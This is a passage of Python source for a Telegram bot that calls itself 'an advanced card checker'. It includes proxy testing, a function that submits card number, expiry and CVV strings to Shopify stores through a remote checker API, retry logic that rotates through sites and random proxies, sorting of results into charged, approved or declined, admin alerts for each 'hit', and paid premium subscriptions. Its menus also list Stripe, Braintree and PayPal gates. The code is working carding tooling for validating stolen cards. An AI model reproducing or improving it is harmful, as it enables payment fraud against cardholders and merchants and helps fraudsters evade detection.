    tcp_ok = await loop.run_in_executor(_executor, _tcp_check)
    if not tcp_ok:
        return {'proxy': proxy_str, 'status': 'dead',
                'latency_ms': int((time.time() - start) * 1000),
                'external_ip': None,
                'error': f'PORT_{parsed["port"]}_UNREACHABLE'}

    scheme = parsed['scheme']
    proxy_url = parsed['url']
    if scheme in ('socks4', 'socks4a', 'socks5', 'socks5h'):
        return await _test_socks_proxy_requests(
            proxy_str, scheme, parsed['host'], parsed['port'],
            parsed['username'], parsed['password'], start, timeout_per_url
        )

    def _http_test():
        try:
            proxies = {'http': proxy_url, 'https': proxy_url}
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Accept': 'application/json',
                'Connection': 'close',
            }
            test_urls = [
                'http://httpbin.org/ip',
                'http://ip-api.com/json/?fields=status,query,country',
                'http://ipinfo.io/json',
            ]
            last_error = None
            for test_url in test_urls:
                try:
                    r = requests.get(test_url, proxies=proxies, timeout=timeout_per_url,
                                     verify=False, headers=headers)
                    if r.status_code == 200 and r.text:
                        detected_ip = None
                        try:
                            data = r.json()
                            detected_ip = (data.get('origin', '').split(',')[0].strip() or
                                         data.get('query', '').strip() or
                                         data.get('ip', '').strip())
                        except Exception:
                            detected_ip = r.text.strip()[:60]
                        return {'status': 'alive', 'external_ip': detected_ip,
                                'test_url': test_url, 'error': None}
                except requests.exceptions.ProxyError as e:
                    err_str = str(e).lower()
                    last_error = f'proxy: {str(e)[:60]}'
                    if '407' in err_str or 'auth' in err_str:
                        return {'status': 'auth_failed', 'external_ip': None,
                                'test_url': None, 'error': 'auth_required'}
                    continue
                except requests.exceptions.Timeout:
                    last_error = 'timeout'
                    continue
                except requests.exceptions.ConnectionError as e:
                    last_error = f'conn: {str(e)[:60]}'
                    continue
                except Exception as e:
                    last_error = f'{type(e).__name__}'
                    continue
            return {'status': 'dead', 'external_ip': None, 'test_url': None,
                    'error': last_error or 'all_failed'}
        except Exception as e:
            return {'status': 'dead', 'external_ip': None, 'test_url': None,
                    'error': f'{type(e).__name__}: {str(e)[:80]}'}

    result = await loop.run_in_executor(_executor, _http_test)
    latency = int((time.time() - start) * 1000)
    result['latency_ms'] = latency
    result['proxy'] = proxy_str
    return result


async def _test_socks_proxy_requests(proxy_str, scheme, host, port, username, password, start, timeout_per_url):
    if not HAS_SOCKS:
        return {'proxy': proxy_str, 'status': 'error',
                'latency_ms': int((time.time() - start) * 1000),
                'external_ip': None, 'error': 'pysocks_not_installed'}

    def _sync_test():
        try:
            if scheme in ('socks5', 'socks5h'):
                proxy_type = pysocks_lib.SOCKS5
            else:
                proxy_type = pysocks_lib.SOCKS4
            sock = pysocks_lib.socksocket()
            sock.set_proxy(proxy_type, host, port, username=username,
                          password=password, rdns=True)
            sock.settimeout(timeout_per_url)
            try:
                sock.connect(('httpbin.org', 80))
                sock.sendall(b'GET /ip HTTP/1.1\r\nHost: httpbin.org\r\nConnection: close\r\n\r\n')
                response = b''
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response += chunk
                    if len(response) > 4096:
                        break
                if b'200' in response.split(b'\r\n')[0]:
                    body = response.split(b'\r\n\r\n', 1)[-1].decode('utf-8', errors='ignore')
                    try:
                        data = json.loads(body)
                        detected_ip = data.get('origin', '').split(',')[0].strip()
                    except Exception:
                        detected_ip = None
                    return {'status': 'alive', 'external_ip': detected_ip,
                            'test_url': 'http://httpbin.org/ip', 'error': None}
                return {'status': 'dead', 'external_ip': None, 'test_url': None,
                        'error': 'socks_no_200'}
            finally:
                try:
                    sock.close()
                except Exception:
                    pass
        except Exception as e:
            return {'status': 'dead', 'external_ip': None, 'test_url': None,
                    'error': f'socks: {type(e).__name__}: {str(e)[:60]}'}

    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(_executor, _sync_test)
    latency = int((time.time() - start) * 1000)
    result['latency_ms'] = latency
    result['proxy'] = proxy_str
    return result


def load_sites():
    if not os.path.exists(SITES_FILE):
        return []
    sites = []
    with open(SITES_FILE, 'r', encoding='utf-8') as f:
        for line in f:
            s = line.strip()
            if not s or s.startswith('#'):
                continue
            if s.startswith('[') and s.endswith(']'):
                try:
                    parsed = json.loads(s.replace("'", '"'))
                    if isinstance(parsed, list):
                        for p in parsed:
                            if isinstance(p, str) and p.strip():
                                sites.append(p.strip())
                        continue
                except Exception:
                    pass
            sites.append(s)
    return sites


def save_sites(sites):
    with open(SITES_FILE, 'w', encoding='utf-8') as f:
        f.write('\n'.join(sites))


def load_sites_prices():
    return load_json(SITES_PRICES_FILE)


def save_sites_prices(data):
    save_json(SITES_PRICES_FILE, data)


def get_user_proxies(user_id):
    return load_user_proxies(user_id)


# ═══════════════════════════════════════════════════════════════
#              🛍️ SHOPIFY CHECKER
# ═══════════════════════════════════════════════════════════════

def get_price_from_response(raw_response):
    try:
        if raw_response is None:
            return 0.0
        price = raw_response.get('Price', '-')
        if price and price != '-' and price != '' and price != 0:
            try:
                price_str = str(price)
                price_match = re.search(r'[\$€£]?(\d+\.?\d*)', price_str)
                if price_match:
                    return float(price_match.group(1))
            except Exception:
                pass
        response_msg = raw_response.get('Response', '')
        if response_msg:
            price_match = re.search(r'[\$€£]?(\d+\.?\d*)', response_msg)
            if price_match:
                try:
                    return float(price_match.group(1))
                except Exception:
                    pass
        return 0.0
    except Exception:
        return 0.0


def is_site_dead(response_msg, gateway, price):
    try:
        if not response_msg:
            return True
        response_lower = response_msg.lower()
        not_dead = [
            'card_declined', 'card declined',
            '3ds', 'insufficient',
            'step', 'http 4', 'http 5',
            'could not extract', 'curl:',
            'connection', 'timeout', 'timed out',
            'no available products', 'out of stock',
            'throttled', 'rate limit',
            'retry', 'try again',
        ]
        if any(k in response_lower for k in not_dead):
            return False
        dead_keywords = [
            'domain name not found', 'name or service not known',
            'could not resolve', 'host not found', 'connection refused',
            'network unreachable', 'no route to host', 'invalid url',
            'malformed url', 'site dead', 'site_dead',
            'site not supported', 'invalid site',
            'captcha_required', 'captcha required',
            'cloudflare error', 'cf-error',
        ]
        for keyword in dead_keywords:
            if keyword in response_lower:
                return True
        return False
    except Exception:
        return False


async def check_card(card, site, proxy):
    """فحص كارت Shopify"""
    try:
        parts = card.split('|')
        if len(parts) != 4:
            return {'status': 'Invalid Format', 'message': 'Invalid card format', 'card': card}
        if isinstance(site, dict):
            site = site.get('url', '')
        if not site:
            return {'status': 'Site Error', 'message': 'Empty site URL',
                    'card': card, 'retry': True}
        if not site.startswith('http'):
            site = f'https://{site}'

        proxy_str = None
        if proxy:
            parsed = parse_proxy(proxy)
            if parsed and parsed.get('url'):
                proxy_str = parsed['url']
            else:
                proxy_parts = proxy.split(':')
                if len(proxy_parts) == 4:
                    ip, port, user, password = proxy_parts
                    proxy_str = f"http://{user}:{password}@{ip}:{port}"
                elif len(proxy_parts) == 2:
                    ip, port = proxy_parts
                    proxy_str = f"http://{ip}:{port}"
                else:
                    proxy_str = proxy if '://' in proxy else f"http://{proxy}"

        from urllib.parse import quote
        url = f'{CHECKER_API_URL}?site={quote(site, safe="")}&cc={quote(card, safe="")}'
        if proxy_str:
            url += f'&proxy={quote(proxy_str, safe="")}'
        url += '&key=CHIRAG'

        timeout = aiohttp.ClientTimeout(total=25, connect=8, sock_read=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                if resp.status != 200:
                    return {'status': 'Site Error', 'message': f'HTTP {resp.status}',
                            'card': card, 'retry': True}
                try:
                    raw = await resp.json(content_type=None)
                except Exception:
                    text = await resp.text()
                    return {'status': 'Site Error', 'message': f'Invalid JSON: {text[:100]}',
                            'card': card, 'retry': True}

        if not isinstance(raw, dict):
            return {'status': 'Site Error', 'message': 'API returned non-dict',
                    'card': card, 'retry': True}

        response_msg = raw.get('Response', '') or ''
        price_value = get_price_from_response(raw)
        price_display = f"${price_value:.2f}" if price_value > 0 else '$0.00'
        gateway = raw.get('Gateway') or raw.get('Gate') or 'Shopify'
        response_lower = response_msg.lower()

        logger.info(f"[CHECK_CARD] {site} | {card[:6]} | {response_msg[:80]}")

        charged_flag = str(raw.get('Charged', '')).strip().lower()
        if charged_flag in ('true', '1', 'yes'):
            return {'status': 'Charged', 'message': response_msg, 'card': card,
                    'site': site, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        approved_flag = str(raw.get('Approved', '')).strip().lower()
        if approved_flag in ('true', '1', 'yes'):
            return {'status': 'Approved', 'message': response_msg, 'card': card,
                    'site': site, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        if any(k in response_lower for k in CHARGED_KEYWORDS):
            return {'status': 'Charged', 'message': response_msg, 'card': card,
                    'site': site, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}
        if any(k in response_lower for k in APPROVED_KEYWORDS):
            return {'status': 'Approved', 'message': response_msg, 'card': card,
                    'site': site, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        DECLINED_HINTS = DECLINED_KEYWORDS + [
            'expired_card', 'expired card',
            'do_not_honor', 'generic_decline', 'stolen_card', 'lost_card',
            'pickup_card', 'restricted_card', 'security_violation',
            'incorrect_cvc', 'invalid_cvc', 'invalid_number',
            'incorrect_number', 'transaction_not_allowed',
        ]
        if any(k in response_lower for k in DECLINED_HINTS):
            return {'status': 'Declined', 'message': response_msg, 'card': card,
                    'site': site, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        USELESS = [
            'no_product', 'no product', 'products found',
            'no_session_token', 'no session token',
            'no_shopify_payments_gateway', 'shopify_payments_gateway',
            'site_requires_login', 'requires login', 'login required',
            'throttled', 'rate limit',
            'cart_failed', 'cart failed',
            'timeout', 'timed out',
            'could not', 'failed to',
            'connection', 'curl:',
            'http 4', 'http 5',
            'captcha', 'cloudflare',
            'retry', 'try again',
        ]
        if any(k in response_lower for k in USELESS):
            return {'status': 'Site Error', 'message': response_msg, 'card': card,
                    'retry': True, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        if is_site_dead(response_msg, gateway, price_display):
            return {'status': 'Site Error', 'message': response_msg, 'card': card,
                    'retry': True, 'gateway': gateway, 'price': price_display,
                    'price_value': price_value}

        return {'status': 'Error', 'message': response_msg or 'No response',
                'card': card, 'site': site, 'gateway': gateway,
                'price': price_display, 'price_value': price_value}
    except asyncio.TimeoutError:
        return {'status': 'Site Error', 'message': 'Request timeout',
                'card': card, 'retry': True}
    except Exception as e:
        logger.error(f"[CHECK_CARD] ERROR: {type(e).__name__}: {e}")
        return {'status': 'Site Error', 'message': str(e)[:100],
                'card': card, 'retry': True}


async def check_card_with_retry_worker(card, sites, proxies, max_retries=6, site_retries=2):
    if not sites:
        return {'status': 'Site Error', 'message': 'No sites available',
                'card': card, 'gateway': 'Unknown', 'price': '$0.00',
                'price_value': 0, 'retry': True}
    if not proxies:
        return {'status': 'Site Error', 'message': 'No proxies available',
                'card': card, 'gateway': 'Unknown', 'price': '$0.00',
                'price_value': 0, 'retry': True}

    tried_sites = set()
    site_fail_count = {}
    unknown_responses = []
    deadline = time.time() + 60

    for attempt in range(max_retries):
        if time.time() > deadline:
            logger.warning(f"[RETRY] deadline for {card[:6]}")
            break
        if attempt > 0:
            await asyncio.sleep(0.05)

        available = [s for s in sites if (s['url'] if isinstance(s, dict) else s) not in tried_sites]
        if not available:
            if site_fail_count:
                sorted_sites = sorted(site_fail_count.items(), key=lambda x: x[1])
                site = sorted_sites[0][0]
                if site_fail_count[site] >= site_retries:
                    if len(sorted_sites) > 1:
                        site = sorted_sites[1][0]
                    else:
                        break
            else:
                break
        else:
            site = random.choice(available)
            site_key = site['url'] if isinstance(site, dict) else site
            tried_sites.add(site_key)

        proxy = random.choice(proxies)
        try:
            result = await check_card(card, site, proxy)
        except Exception as e:
            logger.error(f"[RETRY] check_card exception: {e}")
            site_key = site['url'] if isinstance(site, dict) else site
            site_fail_count[site_key] = site_fail_count.get(site_key, 0) + 1
            continue

        status = result.get('status')
        if status in ('Charged', 'Approved'):
            return result
        if status == 'Declined':
            return result
        if status == 'Error':
            return result

        site_key = site['url'] if isinstance(site, dict) else site
        site_fail_count[site_key] = site_fail_count.get(site_key, 0) + 1
        unknown_responses.append(result)

    if unknown_responses:
        return unknown_responses[-1]
    return {'status': 'Site Error', 'message': 'All sites failed after retries',
            'card': card, 'gateway': 'Unknown', 'price': '$0.00', 'price_value': 0}


async def fetch_site_price(site_url, proxy_url=None):
    """زيارة الموقع واستخراج السعر الفعلي من صفحة المنتج"""
    try:
        if not site_url.startswith('http'):
            site_url = f'https://{site_url}'
            
        headers = {
            'User-Agent': random.choice(USER_AGENTS),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
        }
        
        # استخدام aiohttp للسرعة
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout, headers=headers) as session:
            # إذا كان هناك بروكسي
            if proxy_url:
                parsed = parse_proxy(proxy_url)
                if parsed and parsed.get('url'):
                    # ملاحظة: aiohttp لا يدعم البروكسي بسهولة بدون aiohttp_socks أو إعدادات معينة
                    # هنا نستخدم requests في thread منفصل للتبسيط
                    pass 
            
            async with session.get(site_url, allow_redirects=True, ssl=False) as resp:
                if resp.status == 200:
                    html = await resp.text()
                    # البحث عن السعر في كود HTML
                    # عادة Shopify يضع السعر في meta tags أو في JSON داخل الصفحة
                    
                    # 1. البحث في الـ Meta Tags (og:price:amount)
                    soup = BeautifulSoup(html, 'html.parser')
                    meta_price = soup.find('meta', property='og:price:amount') or \
                                 soup.find('meta', property='product:price:amount')
                    if meta_price and meta_price.get('content'):
                        return float(meta_price.get('content'))
                        
                    # 2. البحث في سكريبت JSON (Shopify Analytics)
                    price_match = re.search(r'"price":\s*"?(\d+\.?\d*)"?', html)
                    if price_match:
                        return float(price_match.group(1))
                        
                    # 3. البحث عن السعر بالدولار في النص
                    price_match = re.search(r'\$\s*(\d+\.?\d{0,2})', html)
                    if price_match:
                        return float(price_match.group(1))
                        
    except Exception as e:
        logger.error(f"[fetch_price] Error for {site_url}: {e}")
    return 0.0


async def test_site_with_price(site, proxy):
    test_card = "4031631802634151|10|2030|169"
    try:
        if isinstance(site, list):
            site = site[0] if site else ''
        if isinstance(site, dict):
            site = site.get('url', '')
        if not site or not isinstance(site, str):
            return {'site': str(site), 'status': 'dead', 'price': 0.0, 'currency': 'USD', 'gateway': 'Unknown'}
        if not site.startswith('http'):
            site = f'https://{site}'

        proxy_str = None
        if proxy:
            parsed = parse_proxy(proxy)
            if parsed and parsed.get('url'):
                proxy_str = parsed['url']
            else:
                proxy_parts = proxy.split(':')
                if len(proxy_parts) == 4:
                    ip, port, user, password = proxy_parts
                    proxy_str = f"http://{user}:{password}@{ip}:{port}"
                elif len(proxy_parts) == 2:
                    ip, port = proxy_parts
                    proxy_str = f"http://{ip}:{port}"

        from urllib.parse import quote
        url = f'{CHECKER_API_URL}?site={quote(site, safe="")}&cc={quote(test_card, safe="")}'
        if proxy_str:
            url += f'&proxy={quote(proxy_str, safe="")}'
        url += '&key=CHIRAG'

        timeout = aiohttp.ClientTimeout(total=15, connect=5)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                if resp.status != 200:
                    # إذا فشل الـ API، جرب استخراج السعر مباشرة
                    price = await fetch_site_price(site, proxy_str)
                    return {'site': site, 'status': 'alive' if price > 0 else 'dead', 'price': price, 'currency': 'USD', 'gateway': 'Unknown'}
                try:
                    raw = await resp.json()
                except Exception:
                    price = await fetch_site_price(site, proxy_str)
                    return {'site': site, 'status': 'alive' if price > 0 else 'dead', 'price': price, 'currency': 'USD', 'gateway': 'Unknown'}

        if raw is None or not isinstance(raw, dict):
            price = await fetch_site_price(site, proxy_str)
            return {'site': site, 'status': 'alive' if price > 0 else 'dead', 'price': price, 'currency': 'USD', 'gateway': 'Unknown'}

        response_msg = raw.get('Response', '')
        gateway = raw.get('Gateway', '') or raw.get('Gate', '')
        currency = raw.get('Currency', 'USD')
        price_value = get_price_from_response(raw)

        # إذا لم يُرجع الـ API سعراً، جرب استخراجه مباشرة من الموقع
        if price_value == 0.0:
            price_value = await fetch_site_price(site, proxy_str)

        if is_site_dead(response_msg, gateway, price_value):
            return {'site': site, 'status': 'dead', 'price': 0.0, 'currency': currency, 'gateway': gateway}
        return {'site': site, 'status': 'alive', 'price': price_value, 'currency': currency, 'gateway': gateway}
    except asyncio.TimeoutError:
        price = await fetch_site_price(site, proxy_str)
        return {'site': site, 'status': 'alive' if price > 0 else 'dead', 'price': price, 'currency': 'USD', 'gateway': 'Unknown'}
    except Exception:
        price = await fetch_site_price(site, proxy_str)
        return {'site': site, 'status': 'alive' if price > 0 else 'dead', 'price': price, 'currency': 'USD', 'gateway': 'Unknown'}
        
            
                
# ═══════════════════════════════════════════════════════════════
#              👑 PREMIUM + LIMITS + KEYS + BAN
# ═══════════════════════════════════════════════════════════════

def is_premium(user_id):
    uid = str(user_id)
    if user_id in ADMIN_ID:
        return True
    premium = load_json(PREMIUM_FILE)
    entry = premium.get(uid)
    if not entry:
        return False
    try:
        exp = datetime.fromisoformat(entry['expires'])
        if datetime.now() >= exp:
            premium.pop(uid, None)
            save_json(PREMIUM_FILE, premium)
            return False
    except Exception:
        return False
    return True


def add_premium(user_id, hours):
    uid = str(user_id)
    premium = load_json(PREMIUM_FILE)
    now = datetime.now()
    if uid in premium:
        try:
            current = datetime.fromisoformat(premium[uid]['expires'])
            expiry = current + timedelta(hours=hours) if current > now else now + timedelta(hours=hours)
        except Exception:
            expiry = now + timedelta(hours=hours)
    else:
        expiry = now + timedelta(hours=hours)
    premium[uid] = {'expires': expiry.isoformat(), 'activated_at': now.isoformat()}
    save_json(PREMIUM_FILE, premium)
    return expiry


def remove_premium(user_id):
    uid = str(user_id)
    premium = load_json(PREMIUM_FILE)
    if uid in premium:
        premium.pop(uid)
        save_json(PREMIUM_FILE, premium)
        return True
    return False


DEFAULT_FREE_LIMIT_PER_FILE = 250
DEFAULT_FREE_LIMIT_PER_DAY = 500
DEFAULT_PREMIUM_LIMIT_PER_FILE = 5000
DEFAULT_PREMIUM_LIMIT_PER_DAY = 10000


def load_limits():
    defaults = {
        'free_per_file': DEFAULT_FREE_LIMIT_PER_FILE,
        'free_per_day': DEFAULT_FREE_LIMIT_PER_DAY,
        'premium_per_file': DEFAULT_PREMIUM_LIMIT_PER_FILE,
        'premium_per_day': DEFAULT_PREMIUM_LIMIT_PER_DAY,
    }
    data = load_json(LIMITS_FILE)
    if not data:
        save_json(LIMITS_FILE, defaults)
        return defaults
    for k, v in defaults.items():
        if k not in data:
            data[k] = v
    save_json(LIMITS_FILE, data)
    return data


def load_user_limits():
    return load_json(USER_LIMITS_FILE)


def save_user_limits(data):
    save_json(USER_LIMITS_FILE, data)


def get_user_limits(user_id):
    uid = str(user_id)
    
    # ✅ الأدمن ملهوش أي حدود
    if user_id in ADMIN_ID:
        return {'per_file': -1, 'per_day': -1, 'custom': True}
    
    user_limits = load_user_limits()
    if uid in user_limits:
        entry = user_limits[uid]
        return {'per_file': entry.get('per_file', 0),
                'per_day': entry.get('per_day', -1), 'custom': True}
    limits = load_limits()
    if is_premium(user_id):
        return {'per_file': limits.get('premium_per_file', DEFAULT_PREMIUM_LIMIT_PER_FILE),
                'per_day': limits.get('premium_per_day', DEFAULT_PREMIUM_LIMIT_PER_DAY),
                'custom': False}
    return {'per_file': limits.get('free_per_file', DEFAULT_FREE_LIMIT_PER_FILE),
            'per_day': limits.get('free_per_day', DEFAULT_FREE_LIMIT_PER_DAY),
            'custom': False}


def load_banned():
    return load_json(BANNED_FILE)


def save_banned(data):
    save_json(BANNED_FILE, data)


def is_banned(user_id):
    return str(user_id) in load_banned()


def ban_user(user_id):
    banned = load_banned()
    banned[str(user_id)] = {'banned_at': datetime.now().isoformat()}
    save_banned(banned)


def unban_user(user_id):
    banned = load_banned()
    if str(user_id) in banned:
        banned.pop(str(user_id))
        save_banned(banned)
        return True
    return False


def load_keys():
    return load_json(KEYS_FILE)


def save_keys(data):
    save_json(KEYS_FILE, data)


def generate_key():
    chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
    return f"BLACK-{''.join(random.choices(chars, k=15))}"


def redeem_key(user_id, key):
    keys = load_keys()
    key = key.strip().upper()
    if key not in keys:
        return False, "❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐊𝐞𝐲!</b>"
    kdata = keys[key]
    try:
        if datetime.now() > datetime.fromisoformat(kdata['expiry']):
            return False, "❌ <b>𝐓𝐡𝐢𝐬 𝐊𝐞𝐲 𝐇𝐚𝐬 𝐄𝐱𝐩𝐢𝐫𝐞𝐝!</b>"
    except Exception:
        return False, "❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐊𝐞𝐲 𝐃𝐚𝐭𝐚!</b>"
    if kdata['used_count'] >= kdata['user_limit']:
        return False, "❌ <b>𝐊𝐞𝐲 𝐋𝐢𝐦𝐢𝐭 𝐑𝐞𝐚𝐜𝐡𝐞𝐝!</b>"
    if str(user_id) in kdata['used_by']:
        return False, "❌ <b>𝐘𝐨𝐮 𝐀𝐥𝐫𝐞𝐚𝐝𝐲 𝐔𝐬𝐞𝐝 𝐓𝐡𝐢𝐬 𝐊𝐞𝐲!</b>"
    if is_premium(user_id) and user_id not in ADMIN_ID:
        return False, "❌ <b>𝐘𝐨𝐮 𝐀𝐥𝐫𝐞𝐚𝐝𝐲 𝐇𝐚𝐯𝐞 𝐏𝐫𝐞𝐦𝐢𝐮𝐦!</b>"
    hours = kdata.get('hours', 24)
    expiry = add_premium(user_id, hours)
    kdata['used_count'] += 1
    kdata['used_by'].append(str(user_id))
    keys[key] = kdata
    save_keys(keys)
    h = hours if hours < 24 else hours // 24
    u = "𝐇𝐨𝐮𝐫𝐬" if hours < 24 else "𝐃𝐚𝐲𝐬"
    return True, f"""🎉 <b>𝐑𝐞𝐝𝐞𝐞𝐦 𝐒𝐮𝐜𝐜𝐞𝐬𝐬𝐟𝐮𝐥!</b>

👑 <b>𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐀𝐜𝐭𝐢𝐯𝐚𝐭𝐞𝐝</b>
⏳ <b>𝐃𝐮𝐫𝐚𝐭𝐢𝐨𝐧:</b> {h} {u}
📁 <b>𝐄𝐱𝐩𝐢𝐫𝐞𝐬:</b> {expiry.strftime('%Y-%m-%d %H:%M')}

✅ <b>𝐄𝐧𝐣𝐨𝐲 𝐘𝐨𝐮𝐫 𝐏𝐫𝐞𝐦𝐢𝐮𝐦!</b>"""


async def notify_admins_start(user_id, username, first_name, gate_name, cards_count):
    for admin in ADMIN_ID:
        try:
            await bot.send_message(admin, premium_emoji(
                f"🟢 <b>𝐍𝐞𝐰 𝐒𝐜𝐚𝐧 𝐒𝐭𝐚𝐫𝐭𝐞𝐝</b>\n"
                f"👤 {first_name} | @{username or 'N/A'}\n"
                f"📊 {cards_count} cards\n"
                f"🏦 {gate_name}"
            ), parse_mode='html')
        except Exception:
            pass


async def notify_admins_hit(user_id, username, first_name, gate_name, status):
    for admin in ADMIN_ID:
        try:
            emoji = "💎" if status in ("Charged", "Approved", "PASSED") else "🔐" if status == "OTP_REQUIRED" else "✅"
            await bot.send_message(admin, premium_emoji(
                f"{emoji} <b>𝐍𝐞𝐰 𝐇𝐢𝐭</b>\n"
                f"👤 {first_name} | @{username or 'N/A'}\n"
                f"📌 {status}\n"
                f"🏦 {gate_name}"
            ), parse_mode='html')
        except Exception:
            pass


def load_videos():
    return load_json(VIDEOS_FILE).get('videos', [])


def build_video_media(video):
    try:
        file_ref = bytes.fromhex(video['file_reference'])
        doc = types.InputDocument(
            id=video['id'], access_hash=video['access_hash'], file_reference=file_ref,
        )
        return types.InputMediaDocument(id=doc)
    except Exception:
        return None


async def send_start_message(user_id, text, buttons):
    videos = load_videos()
    if not videos:
        try:
            await bot.send_message(user_id, text, buttons=buttons, parse_mode='html', link_preview=False)
        except Exception:
            pass
        return
    video = random.choice(videos)
    media = build_video_media(video)
    if not media:
        try:
            await bot.send_message(user_id, text, buttons=buttons, parse_mode='html', link_preview=False)
        except Exception:
            pass
        return
    try:
        await bot.send_file(user_id, media, caption=text, buttons=buttons, parse_mode='html')
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
    except Exception as e:
        logger.error(f"[Send Start] {e}")
        try:
            await bot.send_message(user_id, text, buttons=buttons, parse_mode='html', link_preview=False)
        except Exception:
            pass


async def smart_edit(event, text, buttons=None):
    try:
        await event.edit(text, buttons=buttons, parse_mode='html', link_preview=False)
        return True
    except Exception:
        pass
    try:
        await event.delete()
    except Exception:
        pass
    try:
        await event.respond(text, buttons=buttons, parse_mode='html', link_preview=False)
        return True
    except Exception:
        return False


# ═══════════════════════════════════════════════════════════════
#              🤖 BOT CLIENT
# ═══════════════════════════════════════════════════════════════

bot = TelegramClient('black_bot', API_ID, API_HASH).start(bot_token=BOT_TOKEN)


# ═══════════════════════════════════════════════════════════════
#              🚀 START COMMAND
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern='/start'))
async def start_handler(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return
    text = f"""🍭 <b>𝐁𝐨𝐭 𝐒𝐭𝐚𝐭𝐮𝐬: 𝐀𝐜𝐭𝐢𝐯𝐞</b> 🍭
━━━━━━━━━━━━━━━━━━━━━━━━
🔥 <b>Bot BlaCk</b> 𝐢𝐬 𝐚𝐧 𝐚𝐝𝐯𝐚𝐧𝐜𝐞𝐝 𝐜𝐚𝐫𝐝 𝐜𝐡𝐞𝐜𝐤𝐞𝐫 🔥

👤 <b>𝐎𝐰𝐧𝐞𝐫</b> :> 🔑 <a href="{SUPPORT_LINK}"><b>𝐁𝐥𝐚𝐂𝐤</b></a> 🔑
👌 <b>𝐇𝐨𝐰 𝐓𝐨 𝐔𝐬𝐞</b> :> 💎 <a href="{SUPPORT_LINK}"><b>𝐂𝐥𝐢𝐜𝐤 𝐇𝐞𝐫𝐞</b></a> 💎
━━━━━━━━━━━━━━━━━━━━━━━━"""
    await send_start_message(user_id, premium_emoji(text), main_menu_kb(user_id))


# ═══════════════════════════════════════════════════════════════
#              🎨 KEYBOARDS
# ═══════════════════════════════════════════════════════════════

def main_menu_kb(user_id):
    buttons = [
        [Button.inline("𝐆𝐚𝐭𝐞𝐰𝐚𝐲𝐬", b"getaways_kb", icon=5445408306669582934),
         Button.inline("𝐓𝐨𝐨𝐥𝐬", b"menu_tools", icon=5348239232852836489)],
        [Button.inline("𝐁𝐮𝐲 𝐒𝐮𝐛𝐬𝐜𝐫𝐢𝐩𝐭𝐢𝐨𝐧", b"buy_subscription", style="success", icon=6267298050205553492)],
        [Button.inline("𝐌𝐲 𝐀𝐜𝐜𝐨𝐮𝐧𝐭", b"account_info", icon=5445174334031166029),
         Button.url("𝐁𝐥𝐚𝐂𝐤", SUPPORT_LINK, icon=5231338559587257737)],
    ]
    if user_id and user_id in ADMIN_ID:
        buttons.append([Button.inline("𝐀𝐝𝐦𝐢𝐧 𝐏𝐚𝐧𝐞𝐥", b"admin_panel", icon=6266995104687330978)])
    return buttons


def gateways_kb():
    status = load_gateways_status()
    stripe_on = status.get("stripe", True)
    shopify_on = status.get("shopify", True)
    braintree_on = status.get("braintree", True)
    paypal_on = status.get("paypal", True)          # ← جديد
    stripe_style = "success" if stripe_on else "danger"
    shopify_style = "success" if shopify_on else "danger"
    braintree_style = "success" if braintree_on else "danger"
    paypal_style = "success" if paypal_on else "danger"   # ← جديد
    stripe_label = "𝚂𝚃𝚁𝙸𝙿𝙴 𝙰𝚄𝚃𝙷" if stripe_on else "𝚂𝚃𝚁𝙸𝙿𝙴 𝙰𝚄𝚃𝙷 🔧"
    shopify_label = " 𝐒𝐡𝐨𝐩𝐢𝐟𝐲 𝐏𝐚𝐲𝐦𝐞𝐧𝐭𝐬" if shopify_on else " 𝐒𝐡𝐨𝐩𝐢𝐟𝐲 🔧"
    braintree_label = " 𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝐕𝐁𝐕" if braintree_on else " 𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 𝐕𝐁𝐕 🔧"
    paypal_label = "𝙿𝙰𝚈𝙿𝙰𝙻 𝙲𝙷𝙰𝚁𝙶𝙴 7$" if paypal_on else " 𝙿𝙰𝚈𝙿𝙰𝙻 𝙲𝙷𝙰𝚁𝙶𝙴 7$ 🔧"   # ← جديد
    return [
        [Button.inline(stripe_label, b"gw_checker", style=stripe_style, icon=5219672809936006424)],
        [Button.inline(shopify_label, b"gw_shopify", style=shopify_style, icon=5447311106030726740)],
        [Button.inline(braintree_label, b"gw_braintree", style=braintree_style, icon=5219672809936006424)],
        [Button.inline(paypal_label, b"gw_paypal", style=paypal_style, icon=5447453226498552490)],
        [Button.inline(" 𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 2.5$ ", b"gw_vitabase", style="success", icon=5219672809936006424)],  # ← جديد
        [Button.inline(" 𝐁𝐚𝐜𝐤", b"menu_main", icon=5445350109862720603)],
    ]


def checker_kb():
    return [
        [Button.inline("/st1", b"gw_help_st1", icon=5343649643685240676)],
        [Button.inline("/mst", b"gw_help_mst", icon=5444908424015934570)],
        [Button.inline("𝐁𝐚𝐜𝐤", b"getaways_kb", icon=5445350109862720603)],
    ]

def paypal_kb():
    return [
        [Button.inline("/pp", b"gw_help_pp", icon=5343649643685240676)],
